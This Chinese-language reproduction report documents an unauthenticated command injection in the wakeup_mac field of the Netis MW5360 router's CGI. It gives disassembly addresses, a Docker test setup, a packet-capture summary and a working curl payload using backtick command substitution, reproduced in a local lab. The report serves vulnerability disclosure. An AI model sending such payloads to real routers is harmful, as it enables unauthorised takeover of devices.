# VULN-mw5360-03-cmdinj-wakeup-mac —— Netis MW5360 V1.0.1.7563 未授权 Wake-on-LAN wakeup_mac 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的 Wake-on-LAN setter `setWOL`（0x414cc0）把请求字段
  `wakeup_mac`（0x4279c4）原样交给 `RunSystemCmd("%s %s", ex_wol, wakeup_mac)`
  （格式串 0x4279d0，调用点 0x414d24）。**对 wakeup_mac 没有任何字符校验**，
  命令替换（反引号 / `$(...)`）会被 shell 求值 → 以设备权限执行任意 OS 命令。**CWE-78**。
- 入口：`POST /cgi-bin/skk_set.cgi`，字段 `wakeup_set=1&wakeup_mac=<payload>`，
  未带任何 Cookie，`skk_get.cgi` 的 `routerState` 返回 `"login_flag":"0"` —— 未授权可达。
- 证据：
  - `evidence/VULN-mw5360-03-cmdinj-wakeup-mac.pcap` —— 68 帧真实抓包，
    sha256 `1c042a46c793d85f12cd0ab5d4d3e4e624b0d7aa045d8f2ff0b2cc044a460710`，
    nonce `RV-48273bff20f3757b16a0d29b`
  - `poc/vuln-mw5360-03-cmdinj-wakeup-mac.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**

## 2. 前置条件与边界

- **无需认证**：PoC 全程不带 Cookie，`routerState` 的 `login_flag` 为 `"0"`。
  `skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）为 `flags=1`，`IGD_GetCgiHandler`（0x407900）在默认
  MIB 下放行（`pMib+0xbe != 1` 或 `pMib+0xe1 == 0`）——该镜像默认状态即命中。
- **入口条件**：请求里必须带 `wakeup_set` 字段（值任意），`loop_set`（0x4193b4）才会在 setter 表
  0x43b2a0 中挑中 "wakeup_set"（第 59 项，函数 0x414cc0）并调用它。不带 `wakeup_set` 时服务端答
  `["-1"]`，setWOL 不被调用（PoC 的第 4 个对照验证了这一点）。
- **无需非默认配置**：容器出厂状态即可触发。
- 与 `VULN-mw5360-01/02` 的区别：这是第三个彼此独立的 handler / 字段（Wake-on-LAN），
  且和 02 一样完全没有过滤。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
- 容器启动：`docker run -itdP --name mw5360_cmd5 <镜像>`，
  `docker port mw5360_cmd5 80/tcp` 得宿主端口（本次抓包时 56213）
- 容器内观测（lab 特有）：`docker exec <容器> /hostbin/busybox sh -c "cat /tmp/wolmk_<nonce>"`

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

docker run -itdP --name mw5360_cmd5 <镜像名>
PORT=$(docker port mw5360_cmd5 80/tcp | sed 's/.*://')

python3 poc/vuln-mw5360-03-cmdinj-wakeup-mac.py --target http://127.0.0.1:$PORT

bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-03-cmdinj-wakeup-mac.py \
     --target http://127.0.0.1:$PORT --cve VULN-mw5360-03-cmdinj-wakeup-mac \
     --iface lo0 --capture-port $PORT --max-secs 30 --update-manifest

# 手工最小复现
curl -s --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-urlencode 'wakeup_mac=`echo${IFS}PWNED>/tmp/x`' \
  --data 'wakeup_set=1&app=wakeup&wl_link=0'
docker exec mw5360_cmd5 /hostbin/busybox cat /tmp/x     # -> PWNED
```

## 5. 判定依据

### 5.1 静态（netis.cgi.mips，基址 0x400000）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 → setter 表 **0x43b2a0**（20 字节/项）第 59 项
  `{"wakeup_set", 0x414cc0 (setWOL), 0, 0, 0}`（名字串 0x4282b0 "wakeup_set"）。
- `setWOL` 0x414cc0（全文仅 26 条指令）：
  - 0x414ce8 `get_form_value(params, "wakeup_mac")`（串 0x4279c4）→ 0x20($fp)
  - 0x414d24 `RunSystemCmd("%s %s" (0x4279d0), "skk_set.c", <file>, 0x396, ex_wol (0x4409a4), wakeup_mac)`
    （`ex_wol` = 0x4409a4，符号名见 dynsym；`%s %s` 的参数在栈上：$sp+0x10=ex_wol，$sp+0x14=wakeup_mac）
  - **函数体内对 wakeup_mac 没有任何字符检查**（无黑名单循环、无 CheckXXX 调用）。
- 该路径下 wakeup_mac 直接进入 shell 命令行 → 反引号 / `$()` 被求值。

### 5.2 动态（本次运行）

- `repro-verify.sh` 判读：`verdict=PASS`，`exit_code=0`，`pcap_packets=68`，
  `pcap_sha256=1c042a46c793d85f12cd0ab5d4d3e4e624b0d7aa045d8f2ff0b2cc044a460710`，
  `nonce=RV-48273bff20f3757b16a0d29b`
- tshark `-Y http`（6 帧 http，3 帧 urlencoded-form）：
  - frame 5/23: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` → 200
  - frame 32/37: `POST /cgi-bin/skk_set.cgi` `wakeup_set=1&wakeup_mac=00%3A11%3A22%3A33%3A44%3A55&app=wakeup&wl_link=0` → 200（对照）
  - frame 46/51: `POST /cgi-bin/skk_set.cgi` `wakeup_mac=%60echo%24%7BIFS%7DWOLPWN_RV_48273...%3E%2Ftmp%2Fwolmk_RV_48273...%60&app=wakeup&wl_link=0` → 200（无 wakeup_set 字段的对照）
  - frame 61/65: `POST /cgi-bin/skk_set.cgi` `wakeup_set=1&wakeup_mac=%60echo%24%7BIFS%7DWOLPWN_RV_48273...%3E%2Ftmp%2Fwolmk_RV_48273...%60&app=wakeup&wl_link=0` → 200
- 触发后容器内 `/tmp/wolmk_RV_48273bff20f3757b16a0d29b` 内容 =
  `WOLPWN_RV_48273bff20f3757b16a0d29b`（文件名与内容均含 nonce；触发前不存在）。

## 6. 对照表

| # | 请求（不带任何 Cookie） | 结果 |
|---|---|---|
| A | `GET skk_get.cgi?...app=routerState` | 200，`"login_flag":"0"` |
| B | `POST ... wakeup_set=1&wakeup_mac=00:11:22:33:44:55` | 200 `["SUCCESS"]`；marker **不存在** |
| C | `POST ... wakeup_mac=<payload>`（无 `wakeup_set` 字段） | 200 `["-1"]`；marker **不存在**（未分派到 setWOL） |
| D | `POST ... wakeup_set=1&wakeup_mac=<payload>` | 200 `["SUCCESS"]`；marker **出现**，内容 `WOLPWN_<nonce>` |

## 7. 没测 / 边界

- 只在 Docker 镜像（qemu-mipsel 用户态）测过，未在真机验证。
- 未确认 `ex_wol`（0x4409a4，.bss，符号名来自 dynsym）在运行时被谁写入；PoC 只用了
  `%s %s` 模板把 wakeup_mac 送进 shell 的事实。这不影响注入成立（marker 已落盘）。
- 未测 `wakeup_set` 其它取值是否改变行为（loop_set 只按字段名匹配，取值为任意串都进 setWOL）。
- `skk_set.cgi` 的未授权可达性依赖镜像默认 MIB，未在设过口令/HTTP 认证的配置下测。
- 未进一步利用（持久化等）。

## 8. 参考

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- 静态依据地址见 §5.1
